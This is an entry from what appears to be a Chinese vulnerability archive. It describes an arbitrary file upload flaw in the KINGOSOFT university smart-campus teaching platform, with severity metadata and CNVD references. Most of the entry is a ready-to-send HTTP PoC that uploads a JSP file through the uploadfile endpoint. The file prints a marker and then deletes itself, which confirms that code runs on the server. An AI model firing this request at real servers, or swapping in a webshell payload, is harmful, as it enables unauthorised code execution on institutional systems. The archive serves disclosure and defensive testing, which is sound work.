---
title: KINGOSOFT高校智慧校园教学综合服务平台 uploadfile 任意文件上传漏洞
cve: ''
severity: 高危
type: 任意上传
vendor: ''
product: 高校智慧校园教学综合服务平台
published: '2025-10-17'
poc: Public
language: http
source: https://vip.vulbox.com/detail/1979144118202404864
biupoc_url: https://poc.biu.life/ti/y7RVFFGJ8-D56ZcFmYYcVlvNsgk-SN0SGPPo12Y-pSVdGzB4TM1iLvfdczCtcwPxsPn8HeXRkl_SQFHqOVXLkLhi988VjvwDDlvwK6WXrd3pBTE7UPDUS2Ktn7c10YmfiO0TrwW7h3PV7t66U9VCwmiS
references:
- https://www.cnvd.org.cn/flaw/show/CNVD-2025-31225
- https://www.cnvd.org.cn/patchInfo/show/788186
- https://wy.zone.ci/bug_detail.php?wybug_id=wooyun-2013-045573
---

# KINGOSOFT高校智慧校园教学综合服务平台 uploadfile 任意文件上传漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/y7RVFFGJ8-D56ZcFmYYcVlvNsgk-SN0SGPPo12Y-pSVdGzB4TM1iLvfdczCtcwPxsPn8HeXRkl_SQFHqOVXLkLhi988VjvwDDlvwK6WXrd3pBTE7UPDUS2Ktn7c10YmfiO0TrwW7h3PV7t66U9VCwmiS) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **漏洞类型**：任意上传
- **影响产品**：高校智慧校园教学综合服务平台
- **收录日期**：2025-10-17
- **PoC 状态**：Public

## 描述

KINGOSOFT高校智慧校园教学综合服务平台 uploadfile 任意文件上传漏洞

## PoC

```http
POST /kyfw/frame/sbxm.sbxm.uploadfile.jsp HTTP/1.1
Host: 
User-Agent: Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/132.0.0.0 Safari/537.36
Accept-Encoding: gzip, deflate
Accept: */*
Connection: keep-alive
Content-Length: 321
Content-Type: multipart/form-data; boundary=e95c51e127eb198c34bb6d95dbc26f30

--e95c51e127eb198c34bb6d95dbc26f30
Content-Disposition: form-data; name="file"; filename="2147e4b8f9.jsp"
Content-Type: application/octet-stream

<% out.println("6fc7d58f94ab46376a24ac1203a9d10c");new java.io.File(application.getRealPath(request.getServletPath())).delete(); %>
--e95c51e127eb198c34bb6d95dbc26f30--
```

独立文件：[`pocs/2025/2025_kingosoft高校智慧校园教学综合服务平台-uploadfile-任意文件上传漏洞.http`](../../pocs/2025/2025_kingosoft高校智慧校园教学综合服务平台-uploadfile-任意文件上传漏洞.http)


## 参考链接

- 来源：https://vip.vulbox.com/detail/1979144118202404864
- https://www.cnvd.org.cn/flaw/show/CNVD-2025-31225
- https://www.cnvd.org.cn/patchInfo/show/788186
- https://wy.zone.ci/bug_detail.php?wybug_id=wooyun-2013-045573
